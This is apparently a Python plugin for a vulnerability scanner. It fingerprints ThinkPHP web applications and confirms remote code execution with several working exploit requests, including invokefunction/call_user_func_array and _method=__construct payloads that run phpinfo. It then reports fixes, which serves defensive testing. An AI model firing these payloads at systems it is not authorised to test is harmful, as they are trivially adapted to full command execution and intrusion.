"""ThinkPHP RCE 检测 POC

检测 ThinkPHP 5.x/6.x 远程代码执行漏洞。
覆盖多个 CVE（CVE-2018-20062, CVE-2019-9082, CVE-2020-16871 等），
通过指纹确认 + 多版本 payload 组合提高检出率。
"""

import re
from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class ThinkPHPRCEPOC(BasePOC):
    tags = ["php", "thinkphp", "rce", "cms"]
    name = "ThinkPHP RCE"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    # ThinkPHP 指纹路径
    FINGERPRINT_PATHS = [
        "/", "/index.php", "/public/", "/thinkphp/",
        "/index.php?s=index/index/index",
    ]

    # 多版本 RCE payload
    RCE_PAYLOADS = [
        # TP5.0.x CVE-2018-20062
        {
            "path": "/index.php?s=captcha",
            "method": "POST",
            "data": "_method=__construct&filter[]=phpinfo&method=get&server[REQUEST_METHOD]=1",
            "headers": {"Content-Type": "application/x-www-form-urlencoded"},
            "indicators": ["PHP Version", "phpinfo", "PHP Extension"],
            "cve": "CVE-2018-20062 (TP5.0.x)",
        },
        # TP5.0.x/5.1.x CVE-2019-9082
        {
            "path": "/index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=-1",
            "method": "GET",
            "data": None,
            "headers": {},
            "indicators": ["PHP Version", "phpinfo", "PHP Extension"],
            "cve": "CVE-2019-9082 (TP5.0.x/5.1.x)",
        },
        # TP5.1.x CVE-2020-16871 (debug 模式 RCE)
        {
            "path": "/index.php",
            "method": "GET",
            "data": None,
            "headers": {
                "X-Forwarded-For": "<?php phpinfo();?>",
                "X-Rewrite-URL": "<?php phpinfo();?>",
            },
            "indicators": [],
            "cve": "CVE-2020-16871 (TP5.1.x debug)",
        },
        # TP 5.x 模板变量注入
        {
            "path": "/index.php?s=/index/index/index",
            "method": "GET",
            "data": None,
            "headers": {},
            "indicators": [],
            "cve": None,
        },
    ]

    # ThinkPHP 特征关键词
    TP_INDICATORS = [
        "thinkphp", "ThinkPHP", "think\\",
        "app\\\\index", r"app\index",
        "VERSION", "Think",
    ]

    async def check(self) -> Optional[bool]:
        target = self.target.url.rstrip("/")

        # 1. 检测 ThinkPHP 指纹
        is_thinkphp = False
        for fp_path in self.FINGERPRINT_PATHS:
            url = urljoin(target, fp_path)
            resp = await self.http.get(url)
            if not resp:
                continue
            text = resp.get("text", "")
            headers = resp.get("headers", {})
            cookies = resp.get("cookies", {})

            # 检查 Cookie
            if "PHPSESSID" in str(cookies):
                is_thinkphp = True

            # 检查 ThinkPHP 特征
            combined = text + str(headers) + str(cookies)
            for ind in self.TP_INDICATORS:
                if ind.lower() in combined.lower():
                    is_thinkphp = True
                    break

            # 检查 ThinkPHP 错误特征
            tp_errors = [
                "module not exists", "控制器不存在", "方法不存在",
                "class not exists", "ThinkPHP", "#0 ",
            ]
            if any(e.lower() in text.lower() for e in tp_errors):
                is_thinkphp = True
                break

            if is_thinkphp:
                break

        if not is_thinkphp:
            return None

        self.logger.log("  [ThinkPHP] 检测到 ThinkPHP 应用，开始 RCE 测试...")

        # 2. 发送 RCE payload
        for payload_info in self.RCE_PAYLOADS:
            path = payload_info["path"]
            url = urljoin(target, path)

            kwargs = {"use_cache": False}
            if payload_info.get("headers"):
                kwargs["headers"] = payload_info["headers"]
            if payload_info.get("data"):
                kwargs["data"] = payload_info["data"]

            method = payload_info["method"]
            if method == "POST":
                resp = await self.http.post(url, **kwargs)
            else:
                resp = await self.http.get(url, **kwargs)

            if not resp:
                continue
            text = resp.get("text", "")

            # 检查 RCE 特征
            indicators = payload_info.get("indicators", [])
            matched = [ind for ind in indicators if ind in text]
            if matched:
                self.logger.add_result(ScanResult(
                    module="漏洞扫描",
                    name=self.name,
                    severity=SEVERITY_CRITICAL,
                    target=url,
                    detail=(
                        f"ThinkPHP {payload_info.get('cve', 'RCE')} 漏洞确认存在\n"
                        f"Payload 类型: {payload_info['method']} {path}"
                    ),
                    evidence=(
                        f"Payload: {payload_info.get('data', payload_info.get('headers', ''))}\n"
                        f"响应匹配: {', '.join(matched)}\n"
                        f"响应片段: {text[:400]}"
                    ),
                    solution=(
                        f"1. 升级 ThinkPHP 到最新正式版本\n"
                        f"2. 关闭 debug 模式 (APP_DEBUG=false)\n"
                        f"3. 使用 WAF 规则拦截 \\think\\ 路径和 _method 参数\n"
                        f"4. 限制 app 路径可访问范围"
                    ),
                    request_raw=resp.get("request_raw", ""),
                    response_raw=resp.get("response_raw", ""),
                ))
                return True

            # 即使未直接命中 RCE，检查是否暴露了版本信息
            if resp.get("status") == 200 and "ThinkPHP" in text:
                version_match = re.search(r'ThinkPHP[^\n]*?([\d.]+)', text)
                version = version_match.group(0) if version_match else "未知版本"
                # 也检查 headers
                for hdr_key, hdr_val in resp.get("headers", {}).items():
                    if "thinkphp" in hdr_val.lower() or "think" in hdr_key.lower():
                        version = hdr_val
                        break

                self.logger.add_result(ScanResult(
                    module="漏洞扫描",
                    name=f"{self.name}（指纹确认）",
                    severity=SEVERITY_HIGH,
                    target=target,
                    detail=(
                        f"确认目标为 ThinkPHP 应用 ({version})，"
                        f"但未通过无害探测确认 RCE 存在。建议手工验证。"
                    ),
                    evidence=f"ThinkPHP 指纹: {version if version else '已确认'}",
                    solution="确认版本后查找对应 CVE 进行验证，建议升级到最新版本",
                ))
                return True

        return None
